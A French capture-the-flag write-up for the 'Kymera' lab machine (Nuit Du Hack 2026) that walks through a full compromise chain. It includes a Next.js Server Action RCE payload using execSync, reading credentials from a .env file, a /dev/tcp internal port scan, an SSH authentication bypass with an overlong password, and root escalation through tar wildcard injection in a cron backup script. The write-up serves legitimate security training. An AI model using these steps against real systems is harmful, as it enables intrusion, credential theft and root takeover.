# Writeup - Kymera

**Auteur** : okymi · **Événement** : Nuit Du Hack 2026 · **Catégorie** : Hacking / Hard · **Points** : 350



## Contexte

La machine Kymera héberge une infrastructure d'une société de consulting fictive.
L'objectif est de compromettre le serveur en deux étapes :

- **user.txt** via une faille RCE dans le portail Next.js (CVE-2025-55182) + un bypass SSH sur un conteneur interne (CVE-2026-123158)
- **root.txt** via une escalade de privilèges par injection de wildcard tar dans un script cron root

IP cible : `192.168.1.6` · Domaine : `kymera.ndh`



## Étape 1 - Reconnaissance

### Port scan

```bash
nmap -sV -p 22,80,443 192.168.1.6
```

```text
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 10.0p2 Debian
80/tcp  open  http     nginx (redirige → 443)
443/tcp open  ssl/http nginx
```

### Site statique et vhost

Le port 443 sert `kymera.ndh` : site vitrine d'une firme de conseil en risque. Pas
d'interface d'administration visible. Dans le pied de page, un lien « Client Portal »
pointe vers `https://portal.kymera.ndh`.

Ajouter le vhost :
```bash
echo "192.168.1.6 kymera.ndh portal.kymera.ndh" >> /etc/hosts
```

### Identification du portail

```bash
curl -sI https://portal.kymera.ndh/
```
```text
X-Powered-By: Next.js
x-nextjs-cache: HIT
```

Next.js 15.0.3 + React 19.0.0 (confirmé dans les chunks JS).



## Étape 2 - Foothold : CVE-2025-55182 (React2Shell)

### Présentation de la CVE

**CVE-2025-55182** - *Next.js Server Action RCE via Prototype Pollution*

Les Server Actions de Next.js 15.0.3 / React 19.0.0 désérialisent les payloads
multipart en objets JavaScript avant d'appeler l'action côté serveur. Un `__proto__`
injecté dans le champ `0` du multipart pollue la chaîne de prototypes de la réponse
RSC et fait exécuter du code JavaScript arbitraire via `child_process.execSync`.

L'exploit fonctionne sur **tout endpoint** portant l'en-tête `Next-Action` ; la valeur
de cet en-tête peut être quelconque.

### Récupérer l'action ID (optionnel)

```bash
curl -sk https://portal.kymera.ndh/contact \
  | grep -oE '"[0-9a-f]{40,}"' | head -1
# → "401f2dfc70bb24729280791b72fa30153a4268bea7"
```

### Payload d'exploitation

Le payload multipart injecte un `_prefix` contenant :

```javascript
var res = process.mainModule.require('child_process')
            .execSync('<COMMANDE>', {timeout:5000})
            .toString().trim();
throw Object.assign(new Error('NEXT_REDIRECT'), {digest: res});
```

L'output de la commande revient dans le champ `digest` de la réponse JSON :
`1:E{"digest":"<OUTPUT>"}`.

### Exploitation avec le PoC public

```bash
# Cloner / télécharger main.py depuis jensnesten/React2Shell-PoC
python3 main.py portal.kymera.ndh 'id'
```

```text
[*] Connecting to portal.kymera.ndh:443 (https)
[+] Command output:
uid=1000(okymi) gid=1000(okymi) groups=1000(okymi)
```

RCE confirmé en tant qu'`okymi` (processus Node.js).

### Trouver les credentials SSH

```bash
python3 main.py portal.kymera.ndh 'cat /home/okymi/webapp/.env'
```

```text
DEPLOY_USER=okymi
DEPLOY_PASS=resilience
```



## Étape 3 - Shell SSH stable

```bash
ssh okymi@kymera.ndh
# password: resilience

okymi@kymera.ndh:~$ id
uid=1000(okymi) gid=1000(okymi) groups=1000(okymi)
```



## Étape 4 - Découverte du réseau interne

```bash
ip route
# 172.18.0.0/16 dev br-2f8c24f983f8 ...

for i in $(seq 1 5); do
  timeout 1 bash -c "echo >/dev/tcp/172.18.0.$i/22" 2>/dev/null \
    && echo "172.18.0.$i:22 open"
done
# → 172.18.0.2:22 open

nc -w2 172.18.0.2 22 | head -1
# SSH-2.0-paramiko_5.1.0
```

Conteneur Alpine interne sur `172.18.0.2:22` avec un serveur SSH paramiko.



## Étape 5 - user.txt : CVE-2026-123158 (sshhole)

### Présentation de la CVE

**CVE-2026-123158** - *Authentication bypass via crypt() truncation on musl libc*

Sur les systèmes Alpine (musl libc), la fonction `crypt()` renvoie `"*"` (indicateur
d'erreur) lorsque le mot de passe dépasse **256 octets**. Dans les versions OpenSSH
vulnérables :

1. Le compte `alpine` a `"*"` comme hash shadow (compte verrouillé)
2. OpenSSH emprunte le sel du compte `svcbackup` (`$6$kymbackup$...`)
3. `crypt(motdepasse_300_octets, "$6$kymbackup$...")` retourne `"*"` sur musl
4. `strcmp("*", "*") == 0` → **authentification acceptée**

### Exploitation

Depuis la VM `okymi` (ou via tunnel local) :

```bash
# Option 1 : depuis okymi@kymera.ndh
sshpass -p "$(python3 -c "print('A'*300)")" \
  ssh -o StrictHostKeyChecking=no alpine@172.18.0.2

# Option 2 : tunnel depuis l'attaquant
ssh -f -N -L 2222:172.18.0.2:22 okymi@kymera.ndh
sshpass -p "$(python3 -c "print('A'*300)")" \
  ssh -o StrictHostKeyChecking=no -p 2222 alpine@127.0.0.1
```

```text
alpine@flagbox:~$ id
uid=1001(alpine) gid=1001(alpine) groups=1001(alpine)

alpine@flagbox:~$ cat /home/alpine/user.txt
KYMO{87e2d32d43667d34f21be3d3779ac712}
```



## Étape 6 - Escalade de privilèges : tar wildcard injection

### Analyse du cron root

```bash
# /etc/cron.d/backup (ou crontab root)
* * * * * root /bin/bash /opt/backup.sh
```

Contenu de `/opt/backup.sh` :

```bash
while IFS= read -r dir; do
    [ -z "$dir" ] && continue
    [ -d "$dir" ] || continue
    cd "$dir" 2>/dev/null && \
      tar czf "$BACKUP_DIR/$(basename "$dir")_$(date +%Y%m%d%H%M).tar.gz" * 2>/dev/null
done < /opt/backup/paths.conf
```

Le script lit `/opt/backup/paths.conf` (appartenant à `alpine`, writable), entre dans
chaque répertoire et exécute `tar ... *`.

Le glob `*` est expandé par le shell **avant** l'appel à tar. Si des fichiers nommés
`--checkpoint=1` et `--checkpoint-action=exec=...` existent dans le répertoire,
ils sont passés à tar comme options.

### Exploitation

```bash
# 1. Préparer le script de privesc
printf '#!/bin/sh\ncp /root/root.txt /tmp/r00t.txt\nchmod 644 /tmp/r00t.txt\n' \
  > /tmp/rootme.sh && chmod 755 /tmp/rootme.sh

# 2. Copier le script dans le répertoire de backup
cp /tmp/rootme.sh /opt/backup/data/rootme.sh

# 3. Créer les fichiers-flags tar dans le même répertoire
touch '/opt/backup/data/--checkpoint=1'
printf '' > '/opt/backup/data/--checkpoint-action=exec=sh rootme.sh'

# 4. S'assurer que paths.conf pointe sur ce répertoire
printf '/opt/backup/data\n' > /opt/backup/paths.conf
```

Après le prochain tick cron (≤ 60 secondes) :

```bash
cat /tmp/r00t.txt
KYMO{43c682b8dca0ae364e9679fa665b7ab6}
```



## Résumé de la chaîne

```text
kymera.ndh:443 (site statique)
  → footer link → portal.kymera.ndh
  → Next.js 15.0.3 identifié
  → CVE-2025-55182 (prototype pollution RSC) → RCE okymi
  → /home/okymi/webapp/.env → DEPLOY_PASS=resilience
  → SSH okymi@kymera.ndh
  → ip route → 172.18.0.0/16 → scan → 172.18.0.2:22
  → CVE-2026-123158 (musl crypt 300 bytes) → shell alpine
  → cat /home/alpine/user.txt → KYMO{87e2d32d43667d34f21be3d3779ac712}
  → /opt/backup.sh (cron root) + /opt/backup/paths.conf (writable)
  → tar wildcard injection → cp /root/root.txt
  → cat /tmp/r00t.txt → KYMO{43c682b8dca0ae364e9679fa665b7ab6}
```



## Outils utilisés

| Outil | Usage |
|-|-|
| nmap | Scan de ports |
| curl | Vhost discovery, fingerprinting |
| React2Shell PoC (`main.py`) | CVE-2025-55182 - RCE Next.js |
| sshpass + ssh | CVE-2026-123158 - bypass Alpine SSH |
| tar wildcard + cron | Escalade root |

## MITRE ATT&CK

T1190 Exploit Public-Facing Application (CVE-2025-55182) ·
T1552.001 Credentials in Files (.env) ·
T1021.004 Remote Services: SSH ·
T1552.004 Private Keys / Credentials in Files ·
T1210 Exploitation of Remote Services (CVE-2026-123158) ·
T1053.003 Scheduled Task/Job: Cron ·
T1574 Hijack Execution Flow (tar wildcard) ·
T1068 Exploitation for Privilege Escalation
